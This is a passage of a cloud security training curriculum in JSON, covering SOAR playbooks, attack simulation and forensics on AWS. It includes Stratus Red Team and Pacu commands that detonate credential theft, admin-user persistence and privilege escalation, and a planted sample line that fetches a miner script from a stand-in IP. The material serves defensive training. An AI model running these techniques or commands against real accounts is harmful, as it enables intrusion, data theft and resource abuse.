      {"q": "Why is an alert on attacker behaviour better than an alert on a known-bad IP address?", "a": "IP addresses sit low on the Pyramid of Pain: attackers change them cheaply by moving to a new VPN or cloud host, so the alert stops working. Behaviour, such as stopping CloudTrail or creating access keys for another user, is needed for the attack to work, so it is much harder to avoid. Indicator matching is still useful for enrichment, but durable detections are built on behaviour."},
      {"q": "Your new rule for 'access key created for another user' fires 30 times a day. What do you do?", "a": "I would look at who is creating the keys. If it is an onboarding automation role, I would exclude that specific role ARN with a documented reason, or better, question why long-lived keys are being created at all. I would keep alerting for human identities and for keys created outside working patterns, and record the tuning in the rule's history so others understand the exception."},
      {"q": "What does detection as code give you that clicking rules into a SIEM does not?", "a": "Version history so you can see who changed a rule and why, peer review through pull requests, automated tests that replay sample events, and the ability to deploy the same rules to several environments. It also makes rules portable when written in Sigma, and makes a lost or broken SIEM configuration easy to rebuild."}
    ]
  },
  "r-soar": {
    "bg": "As cloud estates grew, SOCs found they had more alerts than people, and the first steps of many responses were always the same: look up the resource, tag it, isolate it, take a snapshot, tell the owner. Security orchestration, automation and response (SOAR) tools appeared in the mid-2010s to run those repeatable steps as code, called playbooks, connecting the SIEM, ticketing, chat and cloud APIs. In AWS you can build the same thing yourself with EventBridge to catch findings and Step Functions to run the playbook, which is cheap, auditable and fully under your control. Speed matters in the cloud because stolen credentials can be used to start resources or copy data within minutes. A cloud security engineer is expected to design automation that contains threats fast without breaking production by mistake.",
    "explain": [
      "In topic s-ir you learned the incident response phases: preparation, detection and analysis, containment, eradication, recovery and lessons learned. In the AWS security phase project you built Lambda auto-remediation for public buckets and open security groups. This topic goes one step further: multi-step, auditable response workflows with decision points and human approval, which is what a SOAR playbook is.",
      {"h": "What SOAR does"},
      {"ul": [
        "**Orchestration**: connecting separate tools (SIEM, GuardDuty, EC2, IAM, Slack, ServiceNow) so one workflow can use all of them.",
        "**Automation**: running the steps without a person clicking, in seconds and the same way every time.",
        "**Response**: actions that change things, such as isolating an instance, disabling an access key or blocking an IP, plus case management to record what was done."
      ]},
      "Commercial and open tools include Splunk SOAR (formerly Phantom), Microsoft Sentinel automation rules and playbooks (built on Azure Logic Apps), Google Security Operations SOAR (which came from the Siemplify acquisition), Palo Alto Cortex XSOAR, Tines, and the open-source Shuffle. AWS publishes the Automated Security Response on AWS solution, which ships ready-made remediations for Security Hub findings. In the AI era, vendors add agents that triage alerts and propose actions; the safe pattern is to let them gather context and suggest, while destructive actions still need a rule-based workflow or a human approval.",
      {"h": "The AWS-native design"},
      "A GuardDuty finding is published to EventBridge in the account (and in the delegated administrator account if you use AWS Organizations). An EventBridge rule matches the findings you care about and starts a Step Functions state machine. Step Functions is a workflow service: you describe states in Amazon States Language (ASL), a JSON format, and it runs them in order with retries, branches, parallel steps and waits. Since 2021 it can call most AWS APIs directly through AWS SDK integrations, so many steps need no Lambda code at all. The rule's event pattern, matching high-severity EC2 findings:",
      {"code": "{\n  \"source\": [\"aws.guardduty\"],\n  \"detail-type\": [\"GuardDuty Finding\"],\n  \"detail\": {\n    \"type\": [{\"prefix\": \"UnauthorizedAccess:EC2\"}, {\"prefix\": \"CryptoCurrency:EC2\"}],\n    \"severity\": [{\"numeric\": [\">=\", 7]}]\n  }\n}", "lang": "json"},
      "A shortened state machine that tags the instance, waits for an analyst's approval, then swaps its security groups for a quarantine group with no rules and snapshots its volume for forensics:",
      {"code": "{\n  \"StartAt\": \"TagInstance\",\n  \"States\": {\n    \"TagInstance\": {\n      \"Type\": \"Task\",\n      \"Resource\": \"arn:aws:states:::aws-sdk:ec2:createTags\",\n      \"Parameters\": {\n        \"Resources.$\": \"States.Array($.detail.resource.instanceDetails.instanceId)\",\n        \"Tags\": [{\"Key\": \"ir-status\", \"Value\": \"pending-approval\"}]\n      },\n      \"Next\": \"AskApproval\"\n    },\n    \"AskApproval\": {\n      \"Type\": \"Task\",\n      \"Resource\": \"arn:aws:states:::lambda:invoke.waitForTaskToken\",\n      \"Parameters\": {\n        \"FunctionName\": \"send-approval-to-slack\",\n        \"Payload\": {\"token.$\": \"$$.Task.Token\", \"finding.$\": \"$.detail\"}\n      },\n      \"TimeoutSeconds\": 3600,\n      \"ResultPath\": \"$.approval\",\n      \"Next\": \"Isolate\"\n    },\n    \"Isolate\": {\n      \"Type\": \"Task\",\n      \"Resource\": \"arn:aws:states:::aws-sdk:ec2:modifyInstanceAttribute\",\n      \"Parameters\": {\n        \"InstanceId.$\": \"$.detail.resource.instanceDetails.instanceId\",\n        \"Groups\": [\"sg-0quarantine0000000\"]\n      },\n      \"ResultPath\": null,\n      \"Next\": \"Snapshot\"\n    },\n    \"Snapshot\": {\n      \"Type\": \"Task\",\n      \"Resource\": \"arn:aws:states:::aws-sdk:ec2:createSnapshot\",\n      \"Parameters\": {\n        \"VolumeId.$\": \"$.detail.resource.instanceDetails.volumeId\",\n        \"Description\": \"IR evidence snapshot\"\n      },\n      \"End\": true\n    }\n  }\n}", "lang": "json"},
      "The `.waitForTaskToken` pattern pauses the workflow until something calls `SendTaskSuccess` or `SendTaskFailure` with the token, for example an approve button in Slack. In this simplified example the volume ID is shown as if it were a single field; in a real finding you would look it up first with a `describeInstances` step. Every execution is recorded with its inputs and outputs, which gives you an audit trail for the incident report.",
      {"h": "Containment actions and their side effects"},
      {"ul": [
        "**Isolate an instance**: replace its security groups with an empty quarantine group. Security groups are stateful and existing tracked connections may not be cut immediately, so for urgent cases also apply a deny-all network ACL to the subnet or move the instance to an isolated subnet.",
        "**Compromised IAM user key**: `UpdateAccessKey` to Inactive (reversible) rather than deleting it.",
        "**Compromised role session**: attach a deny policy with an `aws:TokenIssueTime` condition, which is what the console's 'Revoke active sessions' button does, so stolen temporary credentials stop working.",
        "**Never terminate first**: termination destroys memory and possibly disk evidence. Enable termination protection and snapshot instead."
      ]},
      {"h": "Designing safe automation"},
      {"ul": [
        "**Decide what runs fully automatically.** Low-risk, reversible actions (tag, snapshot, notify, disable a key in a sandbox) can be automatic. Isolating a production database server should need a human click.",
        "**Least privilege for the playbook.** The state machine's role can change security groups across the organisation, which makes it a high-value target. Scope it tightly and protect who can edit it.",
        "**Idempotency.** The same finding can arrive more than once; running the playbook twice must not cause harm.",
        "**Allow-lists and guardrails.** Exclude critical resources or require approval for them, by tag.",
        "**Test with replayed events** in a sandbox, and keep the playbook in Terraform and Git like any other code.",
        "**Measure.** Track mean time to contain before and after automation to prove its value."
      ]}
    ],
    "terms": [
      ["SOAR", "Security orchestration, automation and response: tools that run response steps across many systems as automated workflows."],
      ["Playbook", "A defined set of response steps for one type of incident, written for people (runbook) or as code that a SOAR tool executes."],
      ["AWS Step Functions", "An AWS workflow service that runs a sequence of steps, with branching, retries, waiting and parallelism, defined as a state machine."],
      ["State machine", "A workflow made of named states and the transitions between them; in Step Functions each execution is recorded step by step."],
      ["Amazon States Language", "The JSON-based language used to define Step Functions state machines."],
      ["AWS SDK integration", "A Step Functions feature that calls an AWS API directly from a Task state, without writing a Lambda function."],
      ["Task token", "A unique token Step Functions hands to an external process; the workflow pauses until that process returns the token with success or failure."],
      ["Event pattern", "The JSON filter on an EventBridge rule that decides which events the rule matches."],
      ["Quarantine security group", "A security group with no inbound or outbound rules, attached to an instance to cut its network access during an incident."],
      ["Connection tracking", "The way stateful security groups remember existing connections; changing rules may not immediately end connections already tracked."],
      ["Idempotent", "Describes an action that produces the same result whether it runs once or many times, important when events can be delivered twice."],
      ["Mean time to contain", "The average time from detecting an incident to stopping it from spreading; a key metric that automation aims to reduce."]
    ],
    "lab": {
      "title": "Build a quarantine playbook with EventBridge and Step Functions",
      "cost": "Free tier",
      "steps": [
        "In your personal sandbox account (budget alarm on), launch a free-tier t2.micro or t3.micro instance named `ir-victim` and note its instance ID and root volume ID.",
        "Create a security group `quarantine-sg` in the same VPC and delete its default outbound rule so it has no rules at all.",
        "In the Step Functions console create a Standard state machine using the definition from this topic, but without the approval state (link TagInstance straight to Isolate), and put your quarantine group ID in it. Let the console create an execution role, then check its permissions allow only `ec2:CreateTags`, `ec2:ModifyInstanceAttribute` and `ec2:CreateSnapshot`.",
        "Start an execution by hand with this input, using your own IDs: `{\"detail\":{\"resource\":{\"instanceDetails\":{\"instanceId\":\"i-YOURID\",\"volumeId\":\"vol-YOURID\"}}}}`.",
        "Watch the graph view: each state should turn green. In the EC2 console confirm the instance now has only `quarantine-sg`, the tag `ir-status` is set, and a new snapshot exists.",
        "Create an EventBridge rule with the event pattern from this topic targeting the state machine. Enable GuardDuty if it is not already on (it has a free trial; check the current pricing page) and run `aws guardduty create-sample-findings --detector-id YOUR_DETECTOR --finding-types UnauthorizedAccess:EC2/SSHBruteForce`. The sample finding refers to a fake instance, so the execution will start and then fail at the EC2 step: that failure proves the trigger works.",
        "Optional: add the approval state with a Lambda that prints the task token, and approve with `aws stepfunctions send-task-success --task-token TOKEN --task-output '{}'`.",
        "Clean up: terminate the instance, delete the snapshot, quarantine group, rule and state machine, and archive the sample findings."
      ],
      "verify": "The Step Functions execution history shows every state succeeded for your real instance, the instance has only the quarantine group, and a sample GuardDuty finding started a new execution automatically."
    },
    "resources": [
      {"t": "What is Step Functions?", "u": "https://docs.aws.amazon.com/step-functions/latest/dg/welcome.html", "k": "Docs", "free": true},
      {"t": "Processing GuardDuty findings with Amazon EventBridge", "u": "https://docs.aws.amazon.com/guardduty/latest/ug/guardduty_findings_eventbridge.html", "k": "Docs", "free": true},
      {"t": "Using EventBridge for automated response and remediation (Security Hub)", "u": "https://docs.aws.amazon.com/securityhub/latest/userguide/securityhub-cloudwatch-events.html", "k": "Docs", "free": true},
      {"t": "Automated Security Response on AWS", "u": "https://aws.amazon.com/solutions/implementations/automated-security-response-on-aws/", "k": "Tool", "free": true},
      {"t": "AWS incident response playbook samples", "u": "https://github.com/aws-samples/aws-incident-response-playbooks", "k": "Docs", "free": true},
      {"t": "Automation in Microsoft Sentinel", "u": "https://learn.microsoft.com/en-us/azure/sentinel/automation/automation", "k": "Docs", "free": true},
      {"t": "Shuffle open-source SOAR", "u": "https://shuffler.io/", "k": "Tool", "free": true}
    ],
    "check": [
      {"q": "Which response actions would you fully automate and which would you put behind a human approval?", "a": "I would fully automate low-risk, reversible steps: enrichment, tagging, snapshots, notifications, and disabling access keys for human IAM users in non-production. Actions that could cause an outage, such as isolating a production server or revoking a service role used by an application, should need an analyst's approval in the workflow. The line depends on the resource's criticality, which I would read from tags."},
      {"q": "You moved a compromised instance into a quarantine security group but it is still talking to an external IP. Why?", "a": "Security groups are stateful and track existing connections, so changing the group may not end a connection that is already established. To cut it immediately I would add a deny-all network ACL rule on the subnet, which is stateless and applies to all traffic, or move the instance's network interface to an isolated subnet. I would also confirm the outbound connection in VPC Flow Logs."},
      {"q": "Why use Step Functions rather than one large Lambda function for a playbook?", "a": "Step Functions gives a visible, recorded history of every step with its inputs and outputs, which serves as an audit trail. It handles retries, timeouts, branching and long waits, such as an hour for human approval, which a Lambda function's maximum run time cannot. Each step can use a narrow SDK integration, keeping logic simple and easy to change."},
      {"q": "An attacker has stolen temporary credentials from an EC2 instance role. How does your automation stop them?", "a": "Deleting the role would break the application, and temporary credentials stay valid until they expire. Instead the playbook attaches an inline deny-all policy to the role with a condition on aws:TokenIssueTime earlier than now, which invalidates all sessions issued before that moment while new sessions from the real instance keep working. Then it isolates the instance and investigates how the credentials leaked."},
      {"q": "How would you prove that your SOAR investment is worth it?", "a": "I would measure mean time to contain and analyst time per alert before and after automation, using the case records and execution histories. I would also track how many alerts were closed automatically with no human time and how many automated actions had to be rolled back. Those numbers show both speed and safety."}
    ]
  },
  "r-attack": {
    "bg": "A detection rule that has never seen the attack it is meant to catch is only a guess. Red teams (attackers hired to test defences) have long existed, but they are expensive and rare, so defenders built tools to simulate specific attacker techniques on demand. Rhino Security Labs released Pacu in 2018 as an open-source AWS exploitation framework, and Datadog released Stratus Red Team in 2022 to run single, well-documented cloud attack techniques mapped to MITRE ATT&CK, then clean them up. Using these tools to trigger and then detect attacks is called purple teaming or adversary emulation. A cloud security engineer uses them to prove detections work, and must do so only in accounts they own and are allowed to test.",
    "explain": [
      "You have built detections (r-query, r-mitre) and a response playbook (r-soar). Now you need a reliable way to cause the attacks so you can test both. **Rule one: you only ever run these tools in your own sandbox account, with a budget alarm, holding no real data, and never against an employer's or anyone else's account.** Running attack tools against systems you are not authorised to test can be a crime, even if you mean well. AWS publishes a penetration testing policy listing what customers may test on their own resources without prior approval and what is forbidden (for example denial-of-service testing); read it before you start.",
      {"h": "Stratus Red Team: one technique at a time"},
      "Stratus Red Team (by Datadog) is a single Go binary. Each technique has an ID such as `aws.defense-evasion.cloudtrail-stop` and a lifecycle:",
      {"ul": [
        "**warmup**: uses Terraform behind the scenes to create the prerequisites, such as a trail to stop or an instance to steal credentials from.",
        "**detonate**: performs the attack, for example calling `StopLogging`.",
        "**revert**: undoes the detonation where possible, so you can detonate again.",
        "**cleanup**: destroys everything warmup created."
      ]},
      {"code": "stratus list --platform aws\nstratus show aws.persistence.iam-create-admin-user\nstratus detonate aws.defense-evasion.cloudtrail-stop\nstratus status\nstratus cleanup aws.defense-evasion.cloudtrail-stop\nstratus cleanup --all", "lang": "bash"},
      "It uses whatever AWS credentials your shell has, so before running it, check `aws sts get-caller-identity` shows your sandbox account. Useful techniques for this phase's project, each with the detection you should expect:",
      {"ul": [
        "`aws.defense-evasion.cloudtrail-stop`: CloudTrail `StopLogging`; your Sigma rule and GuardDuty `Stealth:IAMUser/CloudTrailLoggingDisabled`.",
        "`aws.persistence.iam-create-admin-user`: `CreateUser` followed by `AttachUserPolicy` with AdministratorAccess.",
        "`aws.credential-access.ec2-steal-instance-credentials`: instance role credentials used from outside the instance; GuardDuty's InstanceCredentialExfiltration findings.",
        "`aws.exfiltration.ec2-share-ebs-snapshot`: `ModifySnapshotAttribute` adding an outside account ID.",
        "`aws.exfiltration.s3-backdoor-bucket-policy`: `PutBucketPolicy` granting another account access.",
        "`aws.discovery.ec2-enumerate-from-instance`: many describe and list calls from one instance role."
      ]},
      "Note that warmup creates real resources (instances, trails, buckets) that cost money while they exist, and some detonations use outside account IDs that Stratus controls only as fake targets. Always run cleanup and check the console afterwards.",
      {"h": "Pacu: an attacker's toolkit"},
      "Pacu is a Python framework that behaves like an attacker who has found a set of keys. You import credentials into a session and run modules, for example:",
      {"code": "pip install -U pacu\npacu\n# inside Pacu:\nimport_keys sandbox-lowpriv\nwhoami\nrun iam__enum_permissions\nrun iam__bruteforce_permissions\nrun ec2__enum\nwhoami", "lang": "bash"},
      "`iam__enum_permissions` asks IAM what the current identity can do; `iam__bruteforce_permissions` tries many read-only calls to find out by trial and error, which produces exactly the burst of AccessDenied errors your r-query detection looks for. Modules such as `iam__privesc_scan` actively attempt privilege escalation and change your account, so run them only in a disposable sandbox and read the module help first. Rhino Security Labs also maintains **CloudGoat**, which builds deliberately vulnerable AWS scenarios with Terraform for you to attack, and the free **flAWS.cloud** challenges teach the same ideas without touching your own account.",
      {"h": "Running a purple-team exercise"},
      {"ul": [
        "**Plan**: choose techniques from your ATT&CK gaps, write down the expected log events and alerts for each, and set a time window.",
        "**Execute**: detonate one technique at a time and note the exact UTC time.",
        "**Observe**: did the raw event reach the SIEM? Did a rule fire? Did the playbook run? How long did each take?",
        "**Record**: a simple table of technique, expected detection, actual result and gap.",
        "**Fix and repeat**: improve the rule or pipeline, then detonate again. Automate this later so detections are regression-tested."
      ]},
      "Other tools you will see: Atomic Red Team (Red Canary's library of small tests, mostly for endpoints but with some cloud tests), Prowler and ScoutSuite for configuration rather than attack, and commercial breach-and-attack-simulation platforms. AI-assisted attack tools are emerging, but the same rule applies: only against what you own.",
      {"h": "Common mistakes"},
      {"ul": [
        "Running a tool with the wrong profile and hitting a real account. Always check `get-caller-identity` first and keep sandbox credentials separate.",
        "Forgetting cleanup, leaving an admin user, a public bucket policy or a shared snapshot behind. That leftover is now a real vulnerability.",
        "Treating 'GuardDuty fired' as the end. Check that your own rule, the SIEM and the playbook also worked.",
        "Not recording timestamps, which makes it hard to match events to the test."
      ]}
    ],
    "terms": [
      ["Red team", "A group that attacks an organisation's systems with permission to test its defences; the blue team defends."],
      ["Purple teaming", "Red and blue teams working together: attacks are run openly so defenders can check and improve each detection."],
      ["Adversary emulation", "Reproducing the specific techniques of real attackers, usually mapped to MITRE ATT&CK, to test defences."],
      ["Stratus Red Team", "An open-source tool from Datadog that runs individual cloud attack techniques, mapped to ATT&CK, with warmup, detonate, revert and cleanup steps."],
      ["Detonation", "Actually executing a simulated attack technique so that it produces real log events."],
      ["Pacu", "An open-source AWS exploitation framework from Rhino Security Labs, with modules for enumeration, privilege escalation, persistence and more."],
      ["CloudGoat", "Rhino Security Labs' tool that deploys deliberately vulnerable AWS scenarios for practising attacks."],
      ["Enumeration", "Systematically listing what exists or what an identity can do, such as users, roles, buckets or permissions."],
      ["Privilege escalation", "Gaining more permissions than you started with, for example by attaching an admin policy to yourself through a misconfigured permission."],
      ["Atomic Red Team", "Red Canary's open library of small, ATT&CK-mapped tests that can be run to check detections."],
      ["Rules of engagement", "The written agreement on what may be tested, when, by whom and how, which must exist before any attack testing."],
      ["Sandbox account", "A separate AWS account used only for learning and testing, holding no real data, with a budget alarm."]
    ],
    "lab": {
      "title": "Detonate five attacks in your sandbox and score your detections",
      "cost": "A few dollars; delete after",
      "steps": [
        "Use only your personal sandbox AWS account with a budget alarm. Create an admin profile for it, run `aws sts get-caller-identity --profile sandbox` and confirm the account ID. Never point these tools at an employer's or anyone else's account.",
        "Download the Stratus Red Team binary for your operating system from its GitHub releases page (or `brew install datadog-labs/pack/stratus-red-team` on macOS), set `AWS_PROFILE=sandbox` and region, and run `stratus list --platform aws`.",
        "Make a table with columns: technique, expected events, expected alert, actual result, time to alert.",
        "Detonate one at a time, noting the UTC time: `aws.defense-evasion.cloudtrail-stop`, `aws.persistence.iam-create-admin-user`, `aws.exfiltration.ec2-share-ebs-snapshot`, `aws.exfiltration.s3-backdoor-bucket-policy`, `aws.credential-access.ec2-steal-instance-credentials`.",
        "For each, check CloudTrail Event history for the expected API calls, then GuardDuty findings, then your Athena or Splunk queries. Fill in the table.",
        "Run `stratus cleanup --all`, then `stratus status` to confirm nothing remains, and check EC2, IAM, S3 and CloudTrail in the console.",
        "Optional: install Pacu (`pip install -U pacu`), import keys for the low-privilege `enum-test` user from the r-query lab, run `iam__bruteforce_permissions`, and confirm your enumeration detection fires.",
        "Write one improvement for each technique that was missed or slow, and delete any keys you created."
      ],
      "verify": "Your table shows, for all five techniques, the CloudTrail event you observed and whether an alert fired, and `stratus status` shows every technique as cold (cleaned up)."
    },
    "resources": [
      {"t": "Stratus Red Team documentation", "u": "https://stratus-red-team.cloud/", "k": "Tool", "free": true},
      {"t": "Stratus Red Team: AWS attack techniques list", "u": "https://stratus-red-team.cloud/attack-techniques/AWS/", "k": "Docs", "free": true},
      {"t": "Pacu (Rhino Security Labs)", "u": "https://github.com/RhinoSecurityLabs/pacu", "k": "Tool", "free": true},
      {"t": "CloudGoat vulnerable-by-design AWS scenarios", "u": "https://github.com/RhinoSecurityLabs/cloudgoat", "k": "Lab", "free": true},
      {"t": "flAWS.cloud challenges", "u": "http://flaws.cloud/", "k": "Lab", "free": true},
      {"t": "AWS penetration testing policy", "u": "https://aws.amazon.com/security/penetration-testing/", "k": "Docs", "free": true},
      {"t": "Atomic Red Team", "u": "https://github.com/redcanaryco/atomic-red-team", "k": "Tool", "free": true}
    ],
    "check": [
      {"q": "What must be in place before you run an attack simulation tool?", "a": "Written permission for the exact accounts and time window, ideally a sandbox account that holds no real data, a budget alarm, and credentials you have confirmed point to that account. The SOC or anyone else watching should know about the test so they do not start a real incident response. You also need a cleanup plan and a way to record what you ran and when."},
      {"q": "You ran the cloudtrail-stop technique but your SIEM rule did not fire, though the event is in CloudTrail. How do you troubleshoot?", "a": "I would trace the pipeline step by step: did the log file reach S3, did the connector ingest it into the SIEM, and does a raw search for the event find it? If the event is in the SIEM, the rule's logic, field names or schedule are wrong, so I would test the rule query by hand over that time window. Each finding becomes a fix and a re-test."},
      {"q": "What is the difference between Stratus Red Team and Pacu?", "a": "Stratus Red Team runs single, atomic techniques mapped to ATT&CK, creates its own prerequisites and cleans them up, which makes it ideal for repeatable detection testing. Pacu is a flexible exploitation framework that behaves like an attacker exploring with stolen keys, chaining enumeration and escalation modules. Stratus suits detection engineering; Pacu suits learning attacker workflow and testing permissions."},
      {"q": "Why should detection tests be repeated regularly, not done once?", "a": "Pipelines and log formats change, rules get edited, and new accounts are added, so a rule that worked in January can silently break by June. Regular, ideally automated, detonations act as regression tests. They also measure time to detect and contain over time."},
      {"q": "A teammate suggests testing Pacu against a company production account 'just read-only'. What do you say?", "a": "No, not without formal approval and rules of engagement, because even read-only enumeration from a new identity can trigger incidents, hit API rate limits that affect applications, and breach policy. The right path is to run it in a sandbox or a dedicated test account first and request authorised testing for production if needed."}
    ]
  },
  "r-forensics": {
    "bg": "Digital forensics is the careful collection and analysis of evidence to work out exactly what happened, in a way that would stand up to scrutiny from management, auditors, insurers or a court. Classic forensics meant unplugging a computer and copying its hard drive with a write blocker. In the cloud there is no disk to pull: servers are virtual, can be deleted in a second, and some, like Lambda functions and Fargate tasks, last only minutes. New methods, such as EBS snapshots, memory capture over SSM and log-based timelines, replaced physical imaging. A cloud security engineer must know how to preserve evidence before automation or a well-meaning engineer destroys it, and how to build a timeline from cloud logs.",
    "explain": [
      "Topic s-ir covered the incident response process and r-soar automated containment. Forensics is the investigation that runs alongside: it answers how the attacker got in, what they touched, what they took, and whether they are still there. Its first rule is to preserve evidence before it changes.",
      {"h": "Order of volatility"},
      "RFC 3227, the guideline for evidence collection, says to collect the most short-lived evidence first. In AWS that means:",
      {"ul": [
        "**Memory** (running processes, network connections, keys in RAM, malware that never touches disk): lost when the instance stops.",
        "**Instance state** (metadata, attached roles, security groups, network interfaces): changes when you contain the instance.",
        "**Disk** (EBS volumes): survives a stop, but is deleted with the instance if 'delete on termination' is set, which is the default for root volumes.",
        "**Logs** (CloudTrail, VPC Flow Logs, S3 access logs, DNS logs, application logs): last as long as your retention, assuming the attacker could not delete them."
      ]},
      {"h": "Acquiring evidence from an EC2 instance"},
      "A typical sequence, ideally run by your playbook from a dedicated forensics account:",
      {"code": "# 1. Stop anyone (or any automation) from terminating it\naws ec2 modify-instance-attribute --instance-id i-0abc123 --disable-api-termination\n\n# 2. Record the instance's metadata as evidence\naws ec2 describe-instances --instance-ids i-0abc123 > i-0abc123-describe.json\n\n# 3. Capture memory (e.g. with AVML or LiME, run through SSM Run Command, writing to an evidence bucket)\n\n# 4. Snapshot every attached volume and tag it with the case number\naws ec2 create-snapshot --volume-id vol-0def456 --description \"Case IR-001 evidence\" --tag-specifications 'ResourceType=snapshot,Tags=[{Key=case,Value=IR-001}]'\n\n# 5. Share the snapshot with the forensics account\naws ec2 modify-snapshot-attribute --snapshot-id snap-0aaa111 --attribute createVolumePermission --operation-type add --user-ids 444455556666\n\n# 6. Contain: quarantine security group (see r-soar)", "lang": "bash"},
      "If the volume is encrypted with the AWS managed key (`aws/ebs`), you cannot share the snapshot directly, because that key cannot be shared; copy it first, re-encrypting with a customer managed KMS key whose key policy allows the forensics account. In the forensics account you create a volume from the snapshot, attach it to an analysis instance in an isolated VPC with no internet access, and mount it read-only so you do not change the evidence: `sudo mount -o ro,noload /dev/nvme1n1p1 /mnt/evidence` (the `noload` option stops ext4 replaying its journal). Hash everything you collect with `sha256sum` and record the hashes.",
      "Memory capture tools for Linux include LiME (a kernel module) and Microsoft's AVML (a single static binary that needs no compilation); the image is then analysed with Volatility 3. Running any tool on the compromised host changes it slightly, so record exactly what you ran and when.",
      {"h": "Chain of custody and the forensics account"},
      "**Chain of custody** is the record of who collected each piece of evidence, when, how, where it was stored and who accessed it. In AWS, keep evidence in a dedicated forensics account in your organisation, in an S3 bucket with versioning and Object Lock, encrypted with its own KMS key, with access limited to the IR team. CloudTrail then records every access, which itself becomes part of the chain.",
      {"h": "Building the timeline from logs"},
      "Most cloud incidents are investigated more from logs than from disks. Pull together, in UTC:",
      {"ul": [
        "**CloudTrail**: every API call by the compromised identity, filtered by `userIdentity.accessKeyId` or the role session name. Look for `GetCallerIdentity` (the attacker checking whose keys they have), listing calls, `CreateAccessKey`, `CreateUser`, `PutBucketPolicy`, `ModifySnapshotAttribute`.",
        "**VPC Flow Logs**: which IPs the instance talked to and how much data left.",
        "**S3 server access logs or CloudTrail data events**: which objects were read.",
        "**Route 53 Resolver query logs**: domains the instance looked up, often revealing command-and-control servers or mining pools.",
        "**Host logs**: `/var/log/auth.log`, shell history and web server logs from the disk image."
      ]},
      "Amazon Detective builds graphs from CloudTrail, Flow Logs and GuardDuty to help you pivot between an identity, an IP and a resource. Open-source tools such as Plaso (log2timeline) and Timesketch merge many sources into one searchable timeline, and Google's Turbinia automates processing of disk images at scale. AWS Security Incident Response is an AWS service that adds triage and access to AWS responders. AI assistants can summarise thousands of CloudTrail events into a readable narrative, but every claim must be checked against the raw events before it goes in a report.",
      {"h": "Serverless and containers"},
      "Lambda functions and Fargate tasks may be gone before you look. For them, evidence is mostly logs: CloudTrail, CloudWatch Logs from the function or task, the function's code version and configuration at the time (`aws lambda get-function --qualifier`), and the container image digest in ECR. GuardDuty Lambda Protection and Runtime Monitoring add runtime signals. Preparation matters more than acquisition here: turn on the logs before an incident.",
      {"h": "Common mistakes"},
      {"ul": [
        "Terminating or rebooting the instance first, destroying memory and possibly the disk.",
        "Logging in with SSH and looking around, which changes timestamps and may alert the attacker.",
        "Analysing in the compromised account, where the attacker may still have access.",
        "Mixing time zones in the timeline, or forgetting CloudTrail's delivery delay.",
        "No chain-of-custody notes, so findings cannot be defended later."
      ]}
    ],
    "terms": [
      ["Digital forensics", "The careful collection, preservation and analysis of digital evidence to reconstruct what happened during an incident."],
      ["Order of volatility", "The principle, from RFC 3227, of collecting the most short-lived evidence (memory) before longer-lasting evidence (disk, logs)."],
      ["Chain of custody", "A documented record of who collected, handled, stored and accessed each piece of evidence, and when."],
      ["EBS snapshot", "A point-in-time copy of an EBS volume stored by AWS, used in forensics as the cloud equivalent of a disk image."],
      ["Memory acquisition", "Copying the contents of a running machine's RAM to a file for later analysis."],
      ["LiME", "Linux Memory Extractor: a loadable kernel module that captures a Linux machine's memory."],
      ["AVML", "Acquire Volatile Memory for Linux: Microsoft's open-source, single-binary Linux memory capture tool."],
      ["Volatility 3", "An open-source framework for analysing memory images to list processes, network connections, loaded modules and more."],
      ["Forensics account", "A separate, tightly controlled AWS account used to store and analyse evidence away from the compromised environment."],
      ["Hash", "A fixed-length fingerprint of a file (for example SHA-256); recording it proves the evidence has not changed since collection."],
      ["Timeline", "An ordered list of events from all sources, in one time zone, used to reconstruct an attacker's actions."],
      ["Amazon Detective", "An AWS service that builds linked graphs from CloudTrail, VPC Flow Logs and GuardDuty to help investigate identities, IPs and resources."],
      ["Read-only mount", "Attaching a disk so that the operating system cannot write to it, protecting evidence from accidental change."]
    ],
    "lab": {
      "title": "Snapshot, mount and investigate a 'compromised' instance",
      "cost": "A few dollars; delete after",
      "steps": [
        "In your personal sandbox account (budget alarm on), launch a free-tier Amazon Linux instance `victim` with an 8 GiB root volume. Connect with Session Manager and plant evidence: `echo 'curl http://198.51.100.7/miner.sh' | sudo tee /tmp/.hidden.sh` and run `history`.",
        "Treat it as compromised from now on. Run `aws ec2 modify-instance-attribute --instance-id i-... --disable-api-termination` and save `aws ec2 describe-instances --instance-ids i-...` output to a file.",
        "Create a snapshot of its volume with a `case` tag as shown in this topic, wait for it to complete, and record the snapshot ID and time in a chain-of-custody note.",
        "Launch a second free-tier instance `analysis` in the same availability zone, ideally in a separate subnet with no internet route. Create a volume from the snapshot in that zone and attach it to `analysis` as `/dev/sdf`.",
        "On `analysis`, run `lsblk` to find the device, then `sudo mkdir /mnt/evidence` and mount it read-only. Amazon Linux uses XFS, so use `sudo mount -o ro,norecovery,nouuid /dev/nvme1n1p1 /mnt/evidence` (`nouuid` is needed because the copy has the same filesystem ID as the analysis root disk).",
        "Find the planted file with `sudo ls -la /mnt/evidence/tmp/`, hash it with `sha256sum`, and read `/mnt/evidence/root/.bash_history` or `/mnt/evidence/home/ec2-user/.bash_history` if present.",
        "Build a short timeline: use CloudTrail Event history to list RunInstances, ModifyInstanceAttribute and CreateSnapshot calls with their UTC times, and add the file timestamps from `stat`.",
        "Clean up: detach and delete the evidence volume, delete the snapshot, remove termination protection and terminate both instances."
      ],
      "verify": "Your notes contain the snapshot ID, the SHA-256 hash of the planted file found on the read-only mount, and a UTC timeline joining CloudTrail events with file timestamps."
    },
    "resources": [
      {"t": "AWS Security Incident Response Guide", "u": "https://docs.aws.amazon.com/whitepapers/latest/aws-security-incident-response-guide/welcome.html", "k": "Docs", "free": true},
      {"t": "Amazon EBS snapshots", "u": "https://docs.aws.amazon.com/ebs/latest/userguide/ebs-snapshots.html", "k": "Docs", "free": true},
      {"t": "What is Amazon Detective?", "u": "https://docs.aws.amazon.com/detective/latest/userguide/what-is-detective.html", "k": "Docs", "free": true},
      {"t": "NIST SP 800-86: Guide to Integrating Forensic Techniques into Incident Response", "u": "https://csrc.nist.gov/pubs/sp/800/86/final", "k": "Docs", "free": true},
      {"t": "Volatility 3", "u": "https://github.com/volatilityfoundation/volatility3", "k": "Tool", "free": true},
      {"t": "LiME Linux Memory Extractor", "u": "https://github.com/504ensicsLabs/LiME", "k": "Tool", "free": true},
      {"t": "Turbinia: automated forensic processing", "u": "https://github.com/google/turbinia", "k": "Tool", "free": true}
    ],
    "check": [
